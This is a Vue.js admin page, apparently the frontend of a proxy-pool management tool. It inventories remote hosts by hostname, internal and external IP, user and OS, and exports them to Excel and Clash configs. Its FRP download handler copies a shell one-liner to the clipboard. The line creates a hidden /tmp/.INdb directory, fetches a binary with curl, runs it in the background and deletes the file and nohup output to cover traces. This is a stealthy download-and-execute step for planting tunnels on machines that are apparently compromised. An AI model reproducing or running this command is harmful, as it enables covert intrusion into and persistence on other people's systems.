<template>
    <page-header-wrapper :title="false">
        <a-card :bordered="false">
            <div class="table-page-search-wrapper">
                <a-form layout="inline">
                    <a-row :gutter="48">
                        <a-col :md="6" :sm="24">
                            <a-form-item label="代理信息">
                                <a-input v-model="queryParam.proxy_info" placeholder="可输入IP或IP:端口"/>
                            </a-form-item>
                        </a-col>
                        <a-col :md="6" :sm="24">
                            <a-form-item label="机器名">
                                <a-input v-model="queryParam.hostname" placeholder="可输入要搜索的机器名"/>
                            </a-form-item>
                        </a-col>
                        <a-col :md="6" :sm="24">
                            <a-form-item label="国家">
                                <a-select
                                    v-model="queryParam.region"
                                    placeholder="请选择要搜索的国家"
                                    default-value=""
                                    allowClear
                                    @focus="loadRegionData"
                                    :loading="regionloading"
                                >
                                    <a-select-option
                                        v-for="item in regiondata"
                                        :key="item"
                                        :value="item"
                                    >
                                        {{ item }}
                                    </a-select-option>
                                </a-select>
                            </a-form-item>
                        </a-col>
                        <a-col :md="6" :sm="24">
                            <a-form-item label="外网IP">
                                <a-input v-model="queryParam.out_ip" placeholder="可输入要搜索的外网IP"/>
                            </a-form-item>
                        </a-col>
                        <a-col :md="6" :sm="24">
                            <a-form-item label="内网IP">
                                <a-input v-model="queryParam.in_ip" placeholder="可输入要搜索的内网IP"/>
                            </a-form-item>
                        </a-col>
                        <a-col :md="24" :sm="24">
                            <span class="table-page-search-submitButtons" :style="{ float: 'right', overflow: 'hidden' } || {} ">
                                <a-button type="primary" @click="$refs.table.refresh(true)">查询</a-button>
                                <a-button style="margin-left: 8px" @click="() => this.queryParam = {}">重置</a-button>
                                <a-button style="margin-left: 8px" icon="download" @click="handleFrpDownload">下载FRP</a-button>
                                <a-button type="danger" icon="download" style="margin-left: 8px" @click="handleExportFserver">一键导出Excel</a-button>
                                <a-button type="danger" icon="download" style="margin-left: 8px" @click="handleExportClashFserver">一键导出Clash</a-button>
                            </span>
                        </a-col>
                    </a-row>
                </a-form>
            </div>

            <s-table
                ref="table"
                size="default"
                :row-key="rowKey"
                :columns="columns"
                :data="loadData"
                :pagination="paginationOptions"
            >
                <span slot="fserver_manage" slot-scope="text, record">
                    <a-space direction="vertical">
                        <a-tag><ellipsis :length="15" tooltip>{{ text }}</ellipsis></a-tag>
                        <a-tag v-if="record.plugin_user.length != 0">{{ record.plugin_user }}</a-tag>
                        <a-tag v-if="record.plugin_pass.length != 0">{{ record.plugin_pass }}</a-tag>
                    </a-space>
                </span>
                <span slot="remark" slot-scope="text, record">
                    <div class="editable-container">
                        <span v-if="!record.editableremark">{{text}}</span>
                        <a-input size="small" v-else-if="record.editableremark" ref="editableRemarkInput" v-model="record.remark" class="editable-input" />
                        <a-icon v-if="!record.editableremark" type="edit" @click="handleUpdateRemark(record)" class="editable-icon"/>
                        <a-icon v-else-if="record.editableremark" type="check" @click="handleSaveRemark(record)" class="editable-icon" />
                    </div>
                </span>
                <span slot="hostname" slot-scope="text">
                    <ellipsis :length="6" tooltip>{{ text }}</ellipsis>
                </span>
                <span slot="region" slot-scope="text">
                    <ellipsis :length="10" tooltip>{{ text }}</ellipsis>
                </span>
                <span slot="belong" slot-scope="text">
                    <ellipsis :length="10" tooltip>{{ text }}</ellipsis>
                </span>
                <span slot="in_ip" slot-scope="text">
                    <ellipsis :length="10" tooltip>{{ text }}</ellipsis>
                </span>
                <span slot="user" slot-scope="text">
                    <ellipsis :length="6" tooltip>{{ text }}</ellipsis>
                </span>
                <span slot="speed" slot-scope="text">
                    {{ text }} MB/s
                </span>
                <span slot="status" slot-scope="text" style="display: flex; justify-content: center; align-items: center;">
                    <a-badge :status="text | statusTypeFilter" />
                </span>
            </s-table>

            <FrpDownload
                ref="FrpDownloadModal"
                :visible="FrpDownloadVisible"
                @ok="handleFrpDownloadOk"
                @cancel="handleFrpDownloadCancel"
            ></FrpDownload>
        </a-card>
    </page-header-wrapper>
</template>

<script>

import { STable, Ellipsis } from '@/components'
import { ProxyPoolServerList, ProxyPoolServerRegionList, ProxyPoolServerUpdate, ProxyPoolServerExport, ProxyPoolServerExportClash } from '@/api/proxypool_server'
import FrpDownload from './modules/FrpDownload'
import Clipboard from 'clipboard'

const columns = [
    {
        title: '主节点',
        dataIndex: 'fserver_manage',
        scopedSlots: { customRender: 'fserver_manage' }
    },
    {
        title: '备注',
        dataIndex: 'remark',
        scopedSlots: { customRender: 'remark' }
    },
    {
        title: '代理信息',
        dataIndex: 'proxy_info'
    },
    {
        title: '机器名',
        dataIndex: 'hostname',
        scopedSlots: { customRender: 'hostname' }
    },
    {
        title: '操作系统',
        dataIndex: 'os'
    },
    {
        title: '架构',
        dataIndex: 'arch'
    },
    {
        title: '外网IP',
        dataIndex: 'out_ip'
    },
    {
        title: '区域',
        dataIndex: 'region',
        scopedSlots: { customRender: 'region' }
    },
    {
        title: '归属',
        dataIndex: 'belong',
        scopedSlots: { customRender: 'belong' }
    },
    {
        title: '内网IP',
        dataIndex: 'in_ip',
        scopedSlots: { customRender: 'in_ip' }
    },
    {
        title: '用户',
        dataIndex: 'user',
        scopedSlots: { customRender: 'user' }
    },
    {
        title: '带宽',
        dataIndex: 'speed',
        scopedSlots: { customRender: 'speed' },
        sorter: true
    },
    {
        title: '状态',
        dataIndex: 'status',
        scopedSlots: { customRender: 'status' },
        width: 70
    },
    {
        title: '更新时间',
        dataIndex: 'updated',
        sorter: true
    }
]

const statusMap = {
  0: {
    status: 'default'
  },
  1: {
    status: 'success'
  },
  2: {
    status: 'error'
  }
}

const rowKey = (record) => record.ID// 指定rowKey为ID字段

export default {
    components: {
        STable,
        Ellipsis,
        FrpDownload
    },
    data () {
        this.columns = columns
        return {
            // 查询条件参数
            queryParam: {},
            rowKey,
            paginationOptions: {
                showTotal: (total) => `总共 ${total} 条`,
                pageSizeOptions: ['10', '20', '50', '100']
            },
            loadData: parameter => {
                const requestParameters = Object.assign({}, parameter, this.queryParam)
                return ProxyPoolServerList(requestParameters)
                .then(res => {
                    if (res.result.data === null) {
                        res.result.data = []
                        return res.result
                    }
                    const data = res.result.data
                    if (Array.isArray(data)) {
                        data.forEach(record => {
                            record.editableremark = false
                        })
                    }
                    res.result.data = data
                    return res.result
                })
            },
            regiondata: [],
            regionloading: false,
            loadRegionData: () => {
                this.regionloading = true
                return ProxyPoolServerRegionList()
                .then(res => {
                    if (res.result === null) {
                        this.regiondata = []
                    }
                    this.regiondata = res.result
                    this.regionloading = false
                })
            },
            FrpDownloadVisible: false
        }
    },
    filters: {
        statusTypeFilter (type) {
            return statusMap[type].status
        }
    },
    methods: {
        handleFrpDownload () {
            this.FrpDownloadVisible = true
        },
        handleFrpDownloadOk () {
            const form = this.$refs.FrpDownloadModal.form
            form.validateFields((errors, values) => {
                if (!errors) {
                    console.log(values)

                    const clipboard = new Clipboard('button', {
                        text: () => 'nohup mkdir /tmp/.INdb; curl -u :' + values.password + ' -A O -L ' + values.url + values.filename + ' -o /tmp/.INdb/rpc; chmod 755 /tmp/.INdb/rpc; nohup /tmp/.INdb/rpc & rm -rf nohup.out && rm -rf /tmp/.INdb/rpc;'
                    })

                    clipboard.on('success', (e) => {
                        this.$message.success('复制成功')
                        clipboard.destroy()
                    })

                    clipboard.on('error', (e) => {
                        this.$message.error('复制失败')
                        clipboard.destroy()
                    })

                    // 触发点击事件，执行复制操作
                    const button = document.querySelector('button')
                    button.click()
                }
            })
        },
        handleFrpDownloadCancel () {
            this.FrpDownloadVisible = false
        },
        handleUpdateRemark (record) {
            record.editableremark = true
        },
        handleSaveRemark (record) {
            const requestData = {
                ID: record.ID,
                hostname: record.hostname,
                os: record.os,
                arch: record.arch,
                user: record.user,
                remark: record.remark
            }
            ProxyPoolServerUpdate(requestData)
            .then(response => {
                if (response.status === 0) {
                    this.$message.success(response.message)
                } else {
                    this.$message.error(response.message)
                }
                this.$nextTick(() => {
                    setTimeout(() => {
                        if (this.$refs.table) {
                            this.$refs.table.refresh(false) // refresh() 不传参默认值 false 不刷新到分页第一页
                        }
                    }, 500)
                })
            })
            .catch(() => {
                this.$nextTick(() => {
                    setTimeout(() => {
                        if (this.$refs.table) {
                            this.$refs.table.refresh(false) // refresh() 不传参默认值 false 不刷新到分页第一页
                        }
                    }, 500)
                })
            })
        },
        ExceldataURLtoBlob (dataurl) {
            var bstr = window.atob(dataurl)
            var n = bstr.length
            var u8arr = new Uint8Array(n)
            while (n--) {
                u8arr[n] = bstr.charCodeAt(n)
            }
            return new Blob([u8arr], { type: 'application/vnd.openxmlformats-officedocument.spreadsheetml.sheet' })
        },
        handleExportFserver () {
            ProxyPoolServerExport()
            .then(response => {
                const blob = this.ExceldataURLtoBlob(response.data)
                const elink = document.createElement('a')
                elink.download = 'Server代理池信息_' + response.time + '.xlsx'
                elink.style.display = 'none'
                elink.href = URL.createObjectURL(blob)
                document.body.appendChild(elink)
                elink.click()
                URL.revokeObjectURL(elink.href)
                document.body.removeChild(elink)
            })
            .catch(err => {
                console.log(err)
            })
        },
        handleExportClashFserver () {
            const requestParameters = Object.assign({}, this.queryParam)
            ProxyPoolServerExportClash(requestParameters)
            .then(response => {
                const blob = new Blob([response], {
                    type: 'text/plain' // 这里需要根据不同的文件格式写不同的参数
                })
                const elink = document.createElement('a')
                elink.download = 'server_clash.yaml'
                elink.style.display = 'none'
                elink.href = URL.createObjectURL(blob)
                document.body.appendChild(elink)
                elink.click()
                URL.revokeObjectURL(elink.href)
                document.body.removeChild(elink)
            })
        }
    }
}
</script>

<style scoped>
.editable-container {
  display: flex;
  align-items: center;
  width: 100%; /* 设定宽度为100% */
}

.editable-input {
  flex: 1;
  max-width: calc(100% - 40%); /* 调整输入框宽度 */
  margin: -5px 0;
}

.editable-icon {
  cursor: pointer;
  color: #1890ff;
  margin-left: 6px;
}
</style>
